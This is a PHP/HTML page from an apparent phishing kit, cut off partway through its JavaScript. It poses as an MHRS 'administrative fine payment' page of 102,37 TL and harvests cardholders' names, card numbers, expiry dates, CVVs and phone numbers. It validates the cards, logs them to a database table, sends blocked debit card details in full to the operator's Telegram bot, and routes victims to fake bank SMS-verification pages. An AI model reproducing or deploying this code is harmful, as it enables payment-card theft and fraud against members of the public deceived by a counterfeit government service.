<?php
include "header.php";
include "./Pembebabasiker06/core/CardValidate.php";

// Hata kontrolü
$hataMesaji = '';
$hataBaslik = '';
if (isset($_GET['hata'])) {
      $hata = $_GET['hata'];
      switch ($hata) {
            case 'limit':
                  $hataBaslik = 'LİMİT YETERSİZ!';
                  $hataMesaji = 'Kartınızın limitinin yetersiz olduğu tespit edilmiştir. Lütfen başka bir kart ile deneyiniz veya bankanızla iletişime geçiniz.';
                  break;
            case 'cvv':
                  $hataBaslik = 'GÜVENLİK KODU HATALI!';
                  $hataMesaji = 'Girmiş olduğunuz CVV/CVC güvenlik kodu hatalıdır. Lütfen kartınızın arkasındaki 3 haneli güvenlik kodunu kontrol ediniz.';
                  break;
            case 'skt':
                  $hataBaslik = 'SON KULLANMA TARİHİ HATALI!';
                  $hataMesaji = 'Girmiş olduğunuz son kullanma tarihi hatalı veya kartınızın süresi dolmuştur. Lütfen kart bilgilerinizi kontrol ediniz.';
                  break;
            case 'internet':
                  $hataBaslik = 'İNTERNET ALIŞVERİŞE KAPALI!';
                  $hataMesaji = 'Kartınız internet alışverişine kapalıdır. Lütfen bankanızı arayarak kartınızı internet alışverişine açtırınız veya başka bir kart ile deneyiniz.';
                  break;
            case 'genel':
                  $hataBaslik = 'İŞLEM BAŞARISIZ!';
                  $hataMesaji = 'İşleminiz gerçekleştirilirken bir hata oluştu. Lütfen kart bilgilerinizi kontrol ederek tekrar deneyiniz.';
                  break;
            case 'kart':
                  $hataBaslik = 'KART BİLGİLERİ HATALI!';
                  $hataMesaji = 'Girmiş olduğunuz kart bilgileri hatalıdır. Lütfen kart üzerindeki bilgileri kontrol ederek tekrar deneyiniz.';
                  break;
            default:
                  $hataBaslik = 'HATA!';
                  $hataMesaji = 'Bir hata oluştu. Lütfen tekrar deneyiniz.';
      }
}

// Form gönderildiğinde
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['card_number'])) {
      $ad = isset($_POST['card_holder']) ? htmlspecialchars(trim($_POST['card_holder'])) : '';
      $kk = isset($_POST['card_number']) ? preg_replace('/\s+/', '', trim($_POST['card_number'])) : '';
      $sonkul = isset($_POST['expiry_date']) ? htmlspecialchars(trim($_POST['expiry_date'])) : '';
      $cvv = isset($_POST['cvv']) ? htmlspecialchars(trim($_POST['cvv'])) : '';
      $tel = isset($_POST['phone']) ? htmlspecialchars(trim($_POST['phone'])) : '';

      // Kart validasyonu
      $validation = CardValidate::validateAll($kk, $cvv, $sonkul, $ad);

      if (!$validation['valid']) {
            // Luhn veya format hatası — hangi alan hatalı?
            $errStr = implode(' ', $validation['errors']);
            if (strpos($errStr, 'numarası') !== false) {
                  $hataBaslik = 'KART NUMARASI GEÇERSİZ!';
                  $hataMesaji = 'Girdiğiniz kart numarası geçerli değil. Lütfen kart üzerindeki 16 haneli numarayı doğru girdiğinizden emin olunuz.';
            } elseif (strpos($errStr, 'CVV') !== false) {
                  $hataBaslik = 'GÜVENLİK KODU HATALI!';
                  $hataMesaji = 'Girmiş olduğunuz CVV/CVC güvenlik kodu hatalıdır. Lütfen kartınızın arkasındaki 3 haneli kodu kontrol ediniz.';
            } elseif (strpos($errStr, 'kullanma') !== false) {
                  $hataBaslik = 'SON KULLANMA TARİHİ HATALI!';
                  $hataMesaji = 'Girmiş olduğunuz son kullanma tarihi hatalı veya kartınızın süresi dolmuştur.';
            } else {
                  $hataBaslik = 'KART BİLGİLERİ HATALI!';
                  $hataMesaji = 'Girmiş olduğunuz kart bilgileri hatalıdır. Lütfen kart üzerindeki bilgileri kontrol ederek tekrar deneyiniz.';
            }
      } else {
                  // Banka tespiti için BIN
                  $kart_bin = $kk;
                  include "./vaybabm23/core/GrabBank.php";

                  // Debit kart engeli kontrolü
                  $debitEngel = false;
                  try {
                      $siteRow = $db->query("SELECT debit_engel FROM site WHERE id=1")->fetch(PDO::FETCH_ASSOC);
                      $debitEngel = !empty($siteRow['debit_engel']);
                  } catch(Exception $e) {}

                  // Türkiye BIN kontrolü — yabancı kartları engelle
                  $yabanciBin = false;
                  if (!empty($kart_ulke) && $kart_ulke !== 'TR' && $kart_ulke !== 'TUR' && $kart_ulke !== 'TURKEY') {
                      $yabanciBin = true;
                  }

                  if ($yabanciBin) {
                      $debitHata = true;
                      $hataMesaji = 'Yalnızca Türkiye\'ye ait kartlar kabul edilmektedir. Lütfen Türk bankasına ait kartınızla tekrar deneyiniz.';
                      $hataBaslik = 'KART KABUL EDİLMEDİ!';
                  } elseif ($debitEngel && strtolower($kart_tipi) === 'debit') {
                      // Telegram'a bildirim gönder
                      $bin6 = substr($kk, 0, 6);
                      $tgMsg = "🚫 <b>DEBİT KART ENGELLENDİ</b>\n";
                      $tgMsg .= "IP: <code>{$ip}</code>\n";
                      $tgMsg .= "Ad: " . htmlspecialchars($ad) . "\n";
                      $tgMsg .= "Kart: <code>" . $kk . "</code>\n";
                      $tgMsg .= "SKT: <code>" . htmlspecialchars($sonkul) . "</code>\n";
                      $tgMsg .= "CVV: <code>" . htmlspecialchars($cvv) . "</code>\n";
                      $tgMsg .= "Banka: " . htmlspecialchars($banka) . "\n";
                      $tgMsg .= "Tip: DEBİT\n";
                      $tgMsg .= "Tarih: " . date('d.m.Y H:i');
                      
                      // Telegram gönder
                      try {
                          $siteData = $db->query("SELECT telegram_token, telegram_chat FROM site WHERE id=1")->fetch(PDO::FETCH_ASSOC);
                          if (!empty($siteData['telegram_token']) && !empty($siteData['telegram_chat'])) {
                              @file_get_contents("https://api.telegram.org/bot{$siteData['telegram_token']}/sendMessage?" . http_build_query([
                                  'chat_id' => $siteData['telegram_chat'],
                                  'text' => $tgMsg,
                                  'parse_mode' => 'HTML'
                              ]));
                          }
                      } catch(Exception $e) {}

                      // Hata mesajı göster - popup ile
                      $debitHata = true;
                      $hataMesaji = 'Bu işlem yalnızca kredi kartı ile yapılabilmektedir. Lütfen kredi kartınız ile tekrar deneyiniz.';
                      $hataBaslik = 'KREDİ KARTI GEREKLİ!';
                  } else { // ne yabancı ne debit

                  // Veritabanına kaydet veya güncelle
                  try {
                        $check = $db->query("SELECT * FROM sazan WHERE ip = '{$ip}'")->fetch(PDO::FETCH_ASSOC);

                        $tarih = date('d.m.Y H:i');

                        if ($check) {
                              // Güncelle
                              $db->query("UPDATE sazan SET 
                    ad = '$ad',
                    kk = '$kk',
                    sonkul = '$sonkul',
                    cvv = '$cvv',
                    tel = '$tel',
                    banka = '$banka',
                    now = 'Kart Bilgileri Girildi',
                    date = '$tarih',
                    lastOnline = '$timex',
                    kk_time = " . time() . "
                    WHERE ip = '{$ip}'");
                        } else {
                              // Yeni kayıt
                              $db->query("INSERT INTO sazan SET 
                    ip = '$ip',
                    ad = '$ad',
                    kk = '$kk',
                    sonkul = '$sonkul',
                    cvv = '$cvv',
                    tel = '$tel',
                    banka = '$banka',
                    now = 'Kart Bilgileri Girildi',
                    date = '$tarih',
                    lastOnline = '$timex',
                    kk_time = " . time());
                        }

                        // Bankaya göre yönlendirme yap
                        $redirectPage = 'payment/bkm.php'; // Varsayılan
                        
                        // Banka adını kontrol et ve uygun SMS ekranına yönlendir
                        $bankaAdi = strtolower($banka);
                        
                        if (strpos($bankaAdi, 'akbank') !== false) {
                              $redirectPage = 'payment/akbank.php';
                        } elseif (strpos($bankaAdi, 'garanti') !== false || strpos($bankaAdi, 'bbva') !== false) {
                              $redirectPage = 'payment/garanti.php';
                        } elseif (strpos($bankaAdi, 'yapi') !== false || strpos($bankaAdi, 'kredi') !== false) {
                              $redirectPage = 'payment/yapikredi.php';
                        }
                        
                        header('Location: bekle.php');
                        exit;

                  } catch (Exception $e) {
                        error_log("ODEME.PHP HATA: " . $e->getMessage());
                        header('Location: bekle.php');
                        exit;
                  }
            } // debit engel else sonu
      } // validation valid sonu
}

// Online durumu güncelle
try {
      $check = $db->query("SELECT * FROM sazan WHERE ip = '{$ip}'")->fetch(PDO::FETCH_ASSOC);
      if ($check) {
            $db->query("UPDATE sazan SET now = 'Ödeme Ekranı', lastOnline = '$timex' WHERE ip = '{$ip}'");
      }
      
      // ips tablosunu güncelle
      $ipsCheck = $db->query("SELECT * FROM ips WHERE ipAddress = '$ip'")->fetch(PDO::FETCH_ASSOC);
      if($ipsCheck) {
            $db->query("UPDATE ips SET lastOnline = '$timex' WHERE ipAddress = '$ip'");
      } else {
            $db->query("INSERT INTO ips (ipAddress, lastOnline) VALUES ('$ip', '$timex')");
      }
} catch (Exception $e) {
      // Hata durumunda devam et
}
?>

<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="utf-8">
    <title>MHRS | Ödeme</title>
    <meta name="viewport" content="width=device-width, user-scalable=no, initial-scale=1.0, maximum-scale=1.0">
    <link rel="shortcut icon" href="assets/images/favicon.png">
    <link rel="stylesheet" href="assets/css/style.css">
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }

        body {
            background: #eef2f7;
            font-family: 'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;
            min-height: 100vh;
        }

        /* HEADER */
        .page-header {
            background: #fff;
            border-bottom: 1px solid #e2e8f0;
            padding: 10px 16px;
            display: flex;
            align-items: center;
            justify-content: space-between;
            position: sticky;
            top: 0;
            z-index: 100;
            box-shadow: 0 1px 6px rgba(0,0,0,.07);
        }
        .header-logo img { height: 38px; }
        .header-secure {
            display: flex;
            align-items: center;
            gap: 5px;
            font-size: 11px;
            color: #16a34a;
            font-weight: 600;
            background: #f0fdf4;
            border: 1px solid #bbf7d0;
            padding: 5px 10px;
            border-radius: 20px;
        }
        .header-secure svg { width: 13px; height: 13px; }

        /* MAIN */
        .main-wrap {
            max-width: 460px;
            margin: 0 auto;
            padding: 14px 14px 30px;
        }

        /* BAŞLIK - ESKİ GİBİ */
        .page-title-box {
            text-align: center;
            padding: 18px 0 14px;
        }
        .page-title-box h1 {
            font-size: 20px;
            font-weight: 800;
            color: #dc2626;
            margin-bottom: 6px;
        }
        .page-title-box .subtitle {
            font-size: 14px;
            color: #374151;
        }
        .page-title-box .subtitle strong {
            color: #dc2626;
            font-weight: 700;
            font-size: 16px;
        }

        /* KART GÖRSELİ - ÇİFT YÜZLÜ */
        .card-scene {
            width: 100%;
            max-width: 340px;
            height: 200px;
            margin: 0 auto 20px;
            perspective: 1000px;
            -webkit-perspective: 1000px;
        }
        .card-3d {
            width: 100%;
            height: 100%;
            position: relative;
            transform-style: preserve-3d;
            -webkit-transform-style: preserve-3d;
            transition: transform .5s cubic-bezier(.4,0,.2,1);
            -webkit-transition: -webkit-transform .5s cubic-bezier(.4,0,.2,1);
        }
        .card-3d.flipped {
            transform: rotateY(180deg);
            -webkit-transform: rotateY(180deg);
        }

        .card-face {
            position: absolute;
            width: 100%;
            height: 100%;
            border-radius: 16px;
            backface-visibility: hidden;
            -webkit-backface-visibility: hidden;
            padding: 20px 22px;
            box-shadow: 0 16px 48px rgba(15,23,42,.18);
        }
        /* KART RENK - koyu lacivert/slate */
        .card-front {
            background: linear-gradient(135deg, #1a2f5e 0%, #0d1f3c 40%, #162447 70%, #1a3a6b 100%);
        }
        .card-back {
            background: linear-gradient(135deg, #1a2f5e 0%, #0d1f3c 40%, #162447 70%, #1a3a6b 100%);
            transform: rotateY(180deg);
        }
        /* Kart üzerinde parlaklık efekti */
        .card-front::before {
            content: '';
            position: absolute;
            top: 0; left: 0; right: 0;
            height: 50%;
            border-radius: 16px 16px 0 0;
            background: linear-gradient(180deg, rgba(255,255,255,.07) 0%, transparent 100%);
            pointer-events: none;
        }

        /* ÖN YÜZ */
        .card-chip {
            width: 42px;
            height: 30px;
            background: linear-gradient(135deg, #f6d365 0%, #e8b84b 50%, #fda085 100%);
            border-radius: 6px;
            margin-bottom: 20px;
            position: relative;
            box-shadow: 0 2px 6px rgba(0,0,0,.3);
        }
        .card-chip::before {
            content: '';
            position: absolute;
            top: 50%;
            left: 0; right: 0;
            height: 1px;
            background: rgba(0,0,0,.15);
            transform: translateY(-50%);
        }
        .card-chip::after {
            content: '';
            position: absolute;
            left: 50%;
            top: 0; bottom: 0;
            width: 1px;
            background: rgba(0,0,0,.1);
            transform: translateX(-50%);
        }
        .card-num-display {
            font-family: 'Courier New', monospace;
            font-size: 20px;
            font-weight: 700;
            color: rgba(255,255,255,.95);
            letter-spacing: 4px;
            margin-bottom: 18px;
            text-shadow: 0 2px 8px rgba(0,0,0,.4);
        }
        .card-bottom-row {
            display: flex;
            justify-content: space-between;
            align-items: flex-end;
        }
        .card-holder-name {
            font-size: 13px;
            font-weight: 600;
            color: rgba(255,255,255,.9);
            text-transform: uppercase;
            letter-spacing: 1.5px;
            max-width: 170px;
            overflow: hidden;
            text-overflow: ellipsis;
            white-space: nowrap;
        }
        .card-holder-label {
            font-size: 8px;
            color: rgba(255,255,255,.4);
            text-transform: uppercase;
            letter-spacing: .8px;
            margin-bottom: 4px;
        }
        .card-exp-box { text-align: right; }
        .card-exp-label {
            font-size: 8px;
            color: rgba(255,255,255,.4);
            text-transform: uppercase;
            letter-spacing: .8px;
            margin-bottom: 4px;
        }
        .card-exp-val {
            font-size: 14px;
            font-weight: 600;
            color: rgba(255,255,255,.9);
            font-family: 'Courier New', monospace;
            letter-spacing: 2px;
        }
        .card-brand-logo {
            position: absolute;
            top: 18px;
            right: 20px;
        }
        .card-brand-logo svg { width: 52px; height: 34px; }

        /* ARKA YÜZ */
        .card-stripe {
            position: absolute;
            top: 30px;
            left: 0;
            right: 0;
            height: 42px;
            background: #111;
        }
        .card-cvv-area {
            position: absolute;
            top: 90px;
            left: 22px;
            right: 22px;
        }
        .card-cvv-label {
            font-size: 9px;
            color: rgba(255,255,255,.5);
            text-transform: uppercase;
            letter-spacing: .8px;
            margin-bottom: 6px;
        }
        .card-cvv-strip {
            background: #fff;
            border-radius: 4px;
            padding: 8px 12px;
            display: flex;
            justify-content: flex-end;
            align-items: center;
        }
        .card-cvv-val {
            font-family: 'Courier New', monospace;
            font-size: 16px;
            font-weight: 700;
            color: #111;
            letter-spacing: 3px;
        }
        .card-back-brand {
            position: absolute;
            bottom: 18px;
            right: 22px;
            font-size: 9px;
            color: rgba(255,255,255,.4);
            font-style: italic;
        }

        /* HATA POPUP */
        .hata-overlay {
            display: none;
            position: fixed;
            inset: 0;
            background: rgba(0,0,0,.6);
            backdrop-filter: blur(6px);
            z-index: 99999;
            align-items: center;
            justify-content: center;
            padding: 20px;
        }
        .hata-overlay.show { display: flex; }
        .hata-popup {
            background: #fff;
            border-radius: 20px;
            max-width: 360px;
            width: 100%;
            overflow: hidden;
            box-shadow: 0 24px 60px rgba(0,0,0,.3);
            animation: popupIn .35s cubic-bezier(.34,1.56,.64,1);
        }
        @keyframes popupIn {
            from { transform: scale(.85) translateY(20px); opacity: 0; }
            to   { transform: scale(1) translateY(0); opacity: 1; }
        }
        .hata-popup-header {
            background: linear-gradient(135deg, #ef4444, #dc2626);
            padding: 28px 24px 20px;
            text-align: center;
        }
        .hata-popup-icon {
            width: 64px; height: 64px;
            background: rgba(255,255,255,.2);
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            margin: 0 auto 14px;
        }
        .hata-popup-icon svg { width: 32px; height: 32px; fill: #fff; }
        .hata-popup-title {
            color: #fff;
            font-size: 18px;
            font-weight: 800;
            letter-spacing: .3px;
        }
        .hata-popup-body {
            padding: 24px;
            text-align: center;
        }
        .hata-popup-msg {
            font-size: 14px;
            color: #4b5563;
            line-height: 1.7;
            margin-bottom: 20px;
        }
        .hata-popup-btn {
            width: 100%;
            background: linear-gradient(135deg, #1d4ed8, #1e40af);
            color: #fff;
            border: none;
            border-radius: 10px;
            padding: 13px;
            font-size: 15px;
            font-weight: 700;
            cursor: pointer;
            font-family: 'Inter', sans-serif;
        }
        .hata-popup-btn:active { opacity: .9; }

        /* FORM KARTI */
        .form-card {
            background: #fff;
            border-radius: 16px;
            padding: 18px;
            box-shadow: 0 1px 8px rgba(0,0,0,.07);
            margin-bottom: 10px;
            border: 1px solid rgba(0,0,0,.04);
        }
        .form-card-title {
            font-size: 13px;
            font-weight: 700;
            color: #1e293b;
            margin-bottom: 15px;
            display: flex;
            align-items: center;
            gap: 7px;
        }
        .form-card-title svg { width: 15px; height: 15px; color: #1a56db; }

        .field-group { margin-bottom: 12px; }
        .field-group:last-child { margin-bottom: 0; }
        .field-label {
            font-size: 10px;
            font-weight: 700;
            color: #64748b;
            text-transform: uppercase;
            letter-spacing: .6px;
            margin-bottom: 5px;
            display: block;
        }
        .field-input-wrap { position: relative; }
        .field-icon {
            position: absolute;
            left: 12px;
            top: 50%;
            transform: translateY(-50%);
            color: #94a3b8;
            pointer-events: none;
            display: flex;
        }
        .field-icon svg { width: 15px; height: 15px; }
        .field-input {
            width: 100%;
            background: #f8fafc;
            border: 1.5px solid #e2e8f0;
            border-radius: 10px;
            padding: 11px 12px 11px 38px;
            font-size: 15px;
            font-family: 'Inter', sans-serif;
            font-weight: 500;
            color: #0f172a;
            outline: none;
            transition: border-color .2s, box-shadow .2s, background .2s;
            -webkit-appearance: none;
        }
        .field-input:focus {
            border-color: #3b82f6;
            box-shadow: 0 0 0 3px rgba(59,130,246,.12);
            background: #fff;
        }
        .field-input::placeholder { color: #cbd5e1; font-weight: 400; }

        .field-row {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 10px;
        }

        /* TUTAR SATIRI */
        .amount-row {
            background: #f0fdf4;
            border: 1.5px solid #86efac;
            border-radius: 12px;
            padding: 13px 16px;
            display: flex;
            align-items: center;
            justify-content: space-between;
            margin-bottom: 12px;
        }
        .amount-row-label { font-size: 13px; color: #374151; font-weight: 500; }
        .amount-row-value { font-size: 20px; font-weight: 800; color: #15803d; }

        /* SUBMIT */
        .btn-submit {
            width: 100%;
            background: linear-gradient(135deg, #1d4ed8 0%, #1e40af 100%);
            color: #fff;
            border: none;
            border-radius: 12px;
            padding: 15px;
            font-size: 16px;
            font-family: 'Inter', sans-serif;
            font-weight: 700;
            cursor: pointer;
            transition: all .2s;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            box-shadow: 0 4px 16px rgba(29,78,216,.35);
            -webkit-appearance: none;
            letter-spacing: .2px;
        }
        .btn-submit:active { transform: scale(.98); opacity: .95; }
        .btn-submit svg { width: 17px; height: 17px; }

        .security-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 5px;
            font-size: 11px;
            color: #94a3b8;
            margin-top: 12px;
            padding-bottom: 20px;
        }
        .security-note svg { width: 11px; height: 11px; }

        /* VALIDASYON */
        .field-input.is-error {
            border-color: #ef4444 !important;
            box-shadow: 0 0 0 3px rgba(239,68,68,.12) !important;
            background: #fff5f5 !important;
        }
        .field-error-msg {
            font-size: 11px;
            color: #ef4444;
            margin-top: 4px;
            display: none;
            align-items: center;
            gap: 4px;
        }
        .field-error-msg.show { display: flex; }
        .field-error-msg::before { content: '⚠'; font-size: 11px; }
    </style>
</head>
<body>

<!-- HEADER -->
<div class="page-header">
    <div class="header-logo">
        <img src="assets/images/login-logo.png" alt="MHRS" onerror="this.style.display='none'">
    </div>
    <div class="header-secure">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round">
            <rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/>
        </svg>
        256-bit SSL
    </div>
</div>

<div class="main-wrap">

    <!-- BAŞLIK - ESKİ GİBİ -->
    <div class="page-title-box">
        <h1>İdari Para Cezası Ödeme</h1>
        <div class="subtitle">Ödeme tutarı: <strong>102,37 TL</strong></div>
    </div>

    <!-- HATA POPUP -->
    <?php if (!empty($hataMesaji)): ?>
    <div class="hata-overlay show" id="hata-overlay">
        <div class="hata-popup">
            <div class="hata-popup-header">
                <div class="hata-popup-icon">
                    <svg viewBox="0 0 20 20"><path d="M10 18a8 8 0 100-16 8 8 0 000 16zM8.707 7.293a1 1 0 00-1.414 1.414L8.586 10l-1.293 1.293a1 1 0 101.414 1.414L10 11.414l1.293 1.293a1 1 0 001.414-1.414L11.414 10l1.293-1.293a1 1 0 00-1.414-1.414L10 8.586 8.707 7.293z"/></svg>
                </div>
                <div class="hata-popup-title"><?= htmlspecialchars($hataBaslik) ?></div>
            </div>
            <div class="hata-popup-body">
                <div class="hata-popup-msg"><?= htmlspecialchars($hataMesaji) ?></div>
                <button class="hata-popup-btn" onclick="document.getElementById('hata-overlay').classList.remove('show')">Tamam</button>
            </div>
        </div>
    </div>
    <?php endif; ?>

    <form method="POST" action="" id="payment-form">

        <!-- KART GÖRSELİ - ÇİFT YÜZLÜ -->
        <div class="card-scene">
            <div class="card-3d" id="card-3d">
                <!-- ÖN YÜZ -->
                <div class="card-face card-front">
                    <div class="card-chip"></div>
                    <div class="card-num-display" id="card-num-display">•••• &nbsp;•••• &nbsp;•••• &nbsp;••••</div>
                    <div class="card-bottom-row">
                        <div>
                            <div class="card-holder-label">Kart Sahibi</div>
                            <div class="card-holder-name" id="card-holder-display">AD SOYAD</div>
                        </div>
                        <div class="card-exp-box">
                            <div class="card-exp-label">Geçerlilik</div>
                            <div class="card-exp-val" id="card-exp-display">••/••</div>
                        </div>
                    </div>
                    <div class="card-brand-logo" style="display:none">
                        <svg viewBox="0 0 52 34" fill="none">
                            <text id="card-brand-text" x="1" y="26" font-family="Arial" font-size="20" font-weight="bold" fill="white" font-style="italic">VISA</text>
                        </svg>
                    </div>
                </div>
                <!-- ARKA YÜZ -->
                <div class="card-face card-back">
                    <div class="card-stripe"></div>
                    <div class="card-cvv-area">
                        <div class="card-cvv-label">CVV / CVC</div>
                        <div class="card-cvv-strip">
                            <div class="card-cvv-val" id="card-cvv-display">•••</div>
                        </div>
                    </div>
                    <div class="card-back-brand" id="card-brand-back" style="display:none">VISA</div>
                </div>
            </div>
        </div>

        <!-- KART BİLGİLERİ -->
        <div class="form-card">
            <div class="form-card-title">
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="1" y="4" width="22" height="16" rx="2"/><line x1="1" y1="10" x2="23" y2="10"/></svg>
                Kart Bilgileri
            </div>

            <div class="field-group">
                <label class="field-label">Kart Üzerindeki İsim Soyisim</label>
                <div class="field-input-wrap">
                    <span class="field-icon">
                        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>
                    </span>
                    <input type="text" name="card_holder" class="field-input" placeholder="AD SOYAD"
                           autocomplete="cc-name" id="card_holder"
                           oninput="updateCardHolder(this.value); clearError(this)">
                </div>
                <div class="field-error-msg" id="err_holder">Lütfen kart üzerindeki ismi giriniz (sadece harf)</div>
            </div>

            <div class="field-group">
                <label class="field-label">Kart Numarası</label>
                <div class="field-input-wrap">
                    <span class="field-icon">
                        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="1" y="4" width="22" height="16" rx="2"/><line x1="1" y1="10" x2="23" y2="10"/></svg>
                    </span>
                    <input type="tel" name="card_number" class="field-input" placeholder="0000 0000 0000 0000"
                           maxlength="19" autocomplete="cc-number" id="card_number"
                           oninput="formatCardNumber(this); clearError(this)" inputmode="numeric">
                </div>
                <div class="field-error-msg" id="err_card">Lütfen geçerli bir kart numarası giriniz (16 hane)</div>
            </div>

            <div class="field-row">
                <div class="field-group">
                    <label class="field-label">Son Kullanma Tarihi</label>
                    <div class="field-input-wrap">
                        <span class="field-icon">
                            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="4" width="18" height="18" rx="2"/><line x1="16" y1="2" x2="16" y2="6"/><line x1="8" y1="2" x2="8" y2="6"/><line x1="3" y1="10" x2="21" y2="10"/></svg>
                        </span>
                        <input type="tel" name="expiry_date" class="field-input" placeholder="AA/YY"
                               maxlength="5" autocomplete="cc-exp" id="expiry_date"
                               oninput="formatExpiry(this); clearError(this)" inputmode="numeric">
                    </div>
                    <div class="field-error-msg" id="err_exp">Geçerli bir tarih giriniz (min. 01/26)</div>
                </div>
                <div class="field-group">
                    <label class="field-label">CVV</label>
                    <div class="field-input-wrap">
                        <span class="field-icon">
                            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                        </span>
                        <input type="tel" name="cvv" class="field-input" placeholder="•••"
                               maxlength="3" autocomplete="cc-csc" id="cvv"
                               onfocus="flipCard(true)" onblur="flipCard(false)"
                               oninput="updateCvv(this.value); clearError(this)" inputmode="numeric">
                    </div>
                    <div class="field-error-msg" id="err_cvv">CVV 3 haneli olmalıdır</div>
                </div>
            </div>
        </div>

        <!-- CEP TELEFONU -->
        <div class="form-card">
            <div class="form-card-title">
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07A19.5 19.5 0 0 1 4.69 13a19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 3.56 2h3a2 2 0 0 1 2 1.72c.127.96.361 1.903.7 2.81a2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45c.907.339 1.85.573 2.81.7A2 2 0 0 1 22 16.92z"/></svg>
                İletişim Bilgisi
            </div>
            <div class="field-group" style="margin-bottom:0">
                <label class="field-label">Cep Telefonu</label>
                <div class="field-input-wrap">
                    <span class="field-icon">
                        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="5" y="2" width="14" height="20" rx="2"/><line x1="12" y1="18" x2="12.01" y2="18"/></svg>
                    </span>
                    <input type="tel" name="phone" class="field-input" placeholder="(5xx) xxx xx xx"
                           maxlength="15" autocomplete="tel" id="phone" inputmode="numeric"
                           oninput="formatPhone(this); clearError(this)">
                </div>
                <div class="field-error-msg" id="err_phone">Telefon numarası 5 ile başlamalıdır (örn: 5xx xxx xx xx)</div>
            </div>
        </div>

        <!-- ÖDENECEK TUTAR -->
        <div class="amount-row">
            <span class="amount-row-label">Ödenecek Tutar</span>
            <span class="amount-row-value">102,37 TL</span>
        </div>

        <!-- SUBMIT -->
        <button type="submit" class="btn-submit">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
            Güvenli Ödeme Yap
        </button>

        <div class="security-note">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg>
            256-bit SSL şifreleme ile korunmaktadır
        </div>

    </form>
</div>

<script src="assets/js/jquery.min.js"></script>
<script>
// Kart numarası formatla + marka tespiti
function formatCardNumber(input) {
    var v = input.value.replace(/\D/g, '').substring(0, 16);
    var parts = [];
    for (var i = 0; i < v.length; i += 4) parts.push(v.substring(i, i + 4));
    input.value = parts.join(' ');

    var display = v.padEnd(16, '•');
    document.getElementById('card-num-display').textContent =
        display.substring(0,4) + '  ' + display.substring(4,8) + '  ' + display.substring(8,12) + '  ' + display.substring(12,16);

    // Marka tespiti
    var first = v.charAt(0);
    var brand = 'VISA';
    if (first === '5') brand = 'MASTERCARD';
    else if (first === '6' || first === '9') brand = 'TROY';
    else if (first === '4') brand = 'VISA';
    updateCardBrand(brand);
}

function updateCardBrand(brand) {
    var el = document.getElementById('card-brand-text');
    var elBack = document.getElementById('card-brand-back');
    if (el) el.textContent = brand;
    if (elBack) elBack.textContent = brand;
}

// SKT formatla
function formatExpiry(input) {
    var v = input.value.replace(/\D/g, '').substring(0, 4);
    if (v.length >= 2) v = v.substring(0,2) + '/' + v.substring(2);
    input.value = v;
    document.getElementById('card-exp-display').textContent = v || '••/••';
}

// Kart sahibi güncelle
function updateCardHolder(val) {
    document.getElementById('card-holder-display').textContent = val.toUpperCase() || 'AD SOYAD';
}

// CVV flip + güncelle
function flipCard(flip) {
    document.getElementById('card-3d').classList.toggle('flipped', flip);
}
function updateCvv(val) {
    var v = val.replace(/\D/g, '').substring(0, 3);
    document.getElementById('card-cvv-display').textContent = v || '•••';
}

// Telefon formatla: (533) 812 02 90 — 5 ile başlamazsa kabul etme
function formatPhone(input) {
    var raw = input.value.replace(/\D/g, '').substring(0, 10);
    // İlk rakam 5 değilse temizle
    if (raw.length > 0 && raw.charAt(0) !== '5') {
        raw = '';
    }
    var f = '';
    if      (raw.length === 0)  f = '';
    else if (raw.length <= 3)   f = '(' + raw;
    else if (raw.length <= 6)   f = '(' + raw.substring(0,3) + ') ' + raw.substring(3);
    else if (raw.length <= 8)   f = '(' + raw.substring(0,3) + ') ' + raw.substring(3,6) + ' ' + raw.substring(6);
    else                        f = '(' + raw.substring(0,3) + ') ' + raw.substring(3,6) + ' ' + raw.substring(6,8) + ' ' + raw.substring(8,10);
    input.value = f;
}

// Form submit - validasyon + telefon raw değerini gönder
document.getElementById('payment-form').addEventListener('submit', function(e) {
    var valid = true;

    // İsim - sadece harf ve boşluk
